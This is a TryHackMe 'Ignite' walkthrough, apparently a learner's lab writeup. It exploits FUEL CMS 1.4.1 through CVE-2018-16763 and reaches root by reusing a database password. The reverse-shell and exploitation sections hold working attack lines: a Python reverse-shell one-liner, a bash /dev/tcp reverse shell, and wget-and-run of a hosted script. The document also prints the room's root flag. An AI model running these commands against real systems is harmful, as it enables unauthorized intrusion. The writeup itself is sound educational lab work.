# TryHackMe — Ignite

A walkthrough of **Ignite** on TryHackMe: identifying FUEL CMS running on a web server, using a public unauthenticated RCE exploit to get command execution, pivoting to a proper reverse shell, and finding the root password sitting in the CMS's own database config file.

| | |
|---|---|
| **Platform** | TryHackMe |
| **Room** | Ignite |
| **Difficulty** | Easy |
| **Category** | Linux |
| **Author** | MuhammadAnasRah |
| **Target IP** | `10.129.180.12` |
| **Attack box** | Kali Linux |
| **Connection** | TryHackMe OpenVPN |

---

## Table of Contents

- [Objective](#objective)
- [Setup](#setup)
- [Reconnaissance & Enumeration](#reconnaissance--enumeration)
- [Vulnerability Analysis](#vulnerability-analysis)
- [Exploitation](#exploitation)
- [Getting a Proper Reverse Shell](#getting-a-proper-reverse-shell)
- [Privilege Escalation](#privilege-escalation)
- [Flags](#flags)
- [Challenges Faced](#challenges-faced)
- [Key Takeaways](#key-takeaways)
- [Tools Used](#tools-used)
- [References](#references)

---

## Objective

Get user and root flags on a Linux box running an outdated CMS, using a publicly documented, unauthenticated remote code execution vulnerability as the only way in.

## Setup

```bash
sudo openvpn <your-connection-file>.ovpn
ping -c 4 10.129.180.12
```

## Reconnaissance & Enumeration

```bash
nmap -sV 10.129.180.12
```

Only one open port this time — **80/tcp, HTTP**. Browsing to the site identified it immediately as **FUEL CMS**, a CodeIgniter-based content management system, and the page content pinned down the exact version: **FUEL CMS 1.4**.

## Vulnerability Analysis

| Field | Details |
|---|---|
| **Vulnerability** | Unauthenticated remote code execution via the page filter parameter |
| **Affected software** | FUEL CMS ≤ 1.4.1 |
| **CVE** | [CVE-2018-16763](https://nvd.nist.gov/vuln/detail/CVE-2018-16763) |
| **Requires authentication** | No |

```bash
searchsploit fuel cms
```

That turned up a public proof-of-concept script matching the version in use: **"Fuel CMS 1.4.1 - Remote Code Execution"** ([Exploit-DB #47138](https://www.exploit-db.com/exploits/47138)).

The exploit works by sending a GET request to `/fuel/pages/select/`, with a crafted, hex-encoded payload in the `filter` query parameter. The decoded payload is a PHP expression fragment that breaks out of whatever string context the filter value normally sits inside, then calls `system()` with an attacker-supplied command — which means arbitrary command execution, with no login required at all.

I pulled the script down, pointed its target URL at `http://10.129.180.12`, and set up a Python virtual environment for its dependencies:

```bash
python3 -m venv venv
source venv/bin/activate
pip install requests
```

## Exploitation

```bash
python3 exploit.py -t http://10.129.180.12
```

```
[*] Testing command execution...
[+] Target is vulnerable! Output: uid=33(www-data) gid=33(www-data) groups=33(www-data)
[+] Shell opened. Type 'exit' or Ctrl+C to quit.

Shell> whoami
www-data
Shell> ls
README.md
assets
composer.json
contributing.md
fuel
index.php
robots.txt
Shell> cat README.md
# FUEL CMS
FUEL CMS is a [CodeIgniter](https://codeigniter.com) based content management system...
```

<img width="1714" height="874" alt="rce upload" src="https://github.com/user-attachments/assets/8c438983-678b-4d6d-a2b5-78178472af4a" />


Confirmed: command execution as `www-data`, no credentials needed, and the directory listing confirms this is in fact the FUEL CMS install.

## Getting a Proper Reverse Shell

The exploit's "Shell>" prompt works, but it's really just sending each command as its own separate HTTP request behind the scenes — not a real interactive shell. I wanted a proper TTY, so the plan was to get the target to pull down and run a reverse shell script of my own.

First attempt: trying to run a Python reverse shell one-liner directly through the exploit's command prompt.

```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.149.34",7777));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);`
```

That one failed outright — the exploit script wraps each typed command inside its own shell substitution under the hood, and the quoting in a long Python one-liner collided with it badly enough that the command never ran cleanly. Aborted with Ctrl+C rather than fight the quoting.

Switched to a simpler, more reliable approach instead: write the reverse shell to a file, host it over HTTP, and have the target fetch and run it directly.

**`rev.sh`:**
```bash
bash -i >& /dev/tcp/192.168.149.34/4444 0>&1
```

```bash
python3 -m http.server 80
```

<img width="1714" height="874" alt="python server" src="https://github.com/user-attachments/assets/3ca7b80a-d889-48d9-9872-a901d0f03f07" />


The access log shows the target hitting `/rev.sh` repeatedly — several attempts before the shell actually connected back cleanly, which also explains why multiple `rev.sh.1`, `rev.sh.2`, ... copies ended up sitting in the web root on the target afterward.

With a listener running:

```bash
nc -lvnp 4444
```

...and the exploit's command shell used to fetch and execute the script on the target:

```bash
wget http://192.168.149.34:80/rev.sh
bash rev.sh
```

```
listening on [any] 4444 ...
connect to [192.168.149.34] from (UNKNOWN) [10.129.180.12] 33382
bash: cannot set terminal process group (956): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ubuntu:/var/www/html$ whoami
www-data
www-data@ubuntu:/var/www/html$ ls
README.md  assets  composer.json  contributing.md  fuel  index.php  rev.sh  rev.sh.1  rev.sh.10 ...
```

<img width="1714" height="874" alt="nc reverse shell" src="https://github.com/user-attachments/assets/fdc0a72f-7f12-48fd-a2b8-ca82cdb0a462" />


A real, interactive shell this time — as `www-data`, matching the exploit's access level, but with proper job control once upgraded (below).

## Privilege Escalation

### Looking for the database credentials

FUEL CMS is a CodeIgniter application, which means its database connection details live in a predictable config file:

```bash
cat fuel/application/config/database.php
```

```php
$db['default'] = array(
    'dsn'       => '',
    'hostname'  => 'localhost',
    'username'  => 'root',
    'password'  => 'mememe',
    'database'  => 'fuel_schema',
    'dbdriver'  => 'mysqli',
    ...
);
```

<img width="1714" height="874" alt="database" src="https://github.com/user-attachments/assets/4406259c-a0c5-454d-8bd7-b88af1310110" />


A MySQL root password — `mememe` — sitting in plain text inside the web root. Worth trying against the system's own `root` account too, since password reuse between a database and the OS is an extremely common mistake.

### Upgrading to a full TTY and switching user

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

```
Ctrl+Z
```

```bash
stty raw -echo; fg
```

With a proper interactive terminal now working:

```bash
sudo -l
```

```
[sudo] password for www-data:
Sorry, try again.
[sudo] password for www-data:
sudo: 1 incorrect password attempt
```

No dice there — `www-data` wasn't in the sudoers file, and guessing the account's own password wasn't going to work anyway. Tried the database password against the actual `root` account instead:

```bash
su root
Password: mememe
```

```
root@ubuntu:/var/www/html# whoami
root
```

<img width="1714" height="874" alt="root escalation" src="https://github.com/user-attachments/assets/dc8a8e16-e245-4884-a52a-127431c85428" />


Root, through nothing more exotic than a reused password.

## Flags

```bash
find root
```

```
find: 'root': No such file or directory
```

```bash
locate root.txt
```

```
/root/root.txt
```

```bash
cd /root
ls
cat root.txt
```

```
b9bbcb33e11b80be759c4e844862482d
```

<img width="1714" height="874" alt="root flag" src="https://github.com/user-attachments/assets/a198836b-b7d0-403b-9a82-bded486e7ef1" />


| Flag | Location | Value | Status |
|---|---|---|---|
| User flag | `/home/.../user.txt` | not recorded (found during the session, but the terminal output wasn't saved) | ✅ Captured |
| Root flag | `/root/root.txt` | `b9bbcb33e11b80be759c4e844862482d` | ✅ Captured |

## Challenges Faced

| Problem | How I Handled It |
|---|---|
| Finding the right exploit for FUEL CMS 1.4 | Searched `searchsploit` for "fuel cms," which pointed straight to the Exploit-DB proof-of-concept for CVE-2018-16763 |
| A Python reverse shell one-liner failed silently through the exploit's command prompt | Recognized the exploit was wrapping commands in its own shell substitution, which broke the quoting — switched to writing the payload to a file and fetching it with `wget` instead, sidestepping the quoting problem entirely |
| Didn't know how to turn the exploit's basic shell/netcat session into a fully usable terminal | Looked up the standard `python -c 'import pty; pty.spawn("/bin/bash")'` + `stty raw -echo; fg` upgrade technique, which fixed job control and made `su` actually usable |

## Key Takeaways

- **Outdated, self-hosted CMS software is still a major attack surface.** FUEL CMS 1.4.1 has a fully public, unauthenticated RCE exploit — no login, no social engineering, just a crafted HTTP request.
- **A basic command-execution primitive and a real interactive shell are not the same thing.** The exploit's own "shell" worked for simple commands, but getting a proper TTY — needed for things like `su` to work at all — took an extra reverse-shell step.
- **Database credentials are organizational secrets, not just application secrets.** The MySQL root password living in `database.php` was never meant to double as the Linux root password, but because it did, reading one config file was all it took to escalate fully.
- **A messy first attempt is still useful data.** The failed Python reverse shell one-liner wasn't wasted effort — understanding *why* it failed (command-wrapping and quote-escaping inside the exploit script) is what pointed toward the `wget`-based approach that actually worked.

## Tools Used

- [Nmap](https://nmap.org/) — service enumeration
- [Searchsploit](https://www.exploit-db.com/searchsploit) / [Exploit-DB #47138](https://www.exploit-db.com/exploits/47138) — FUEL CMS RCE proof-of-concept
- Python's built-in `http.server` — serving the reverse shell payload
- Netcat — catching the reverse shell

## References

- [CVE-2018-16763](https://nvd.nist.gov/vuln/detail/CVE-2018-16763)
- [Exploit-DB #47138 — Fuel CMS 1.4.1 Remote Code Execution](https://www.exploit-db.com/exploits/47138)
- [FUEL CMS — Official Project](https://www.getfuelcms.com)

---

*Part of an ongoing series of TryHackMe room writeups documenting my cybersecurity learning path.*

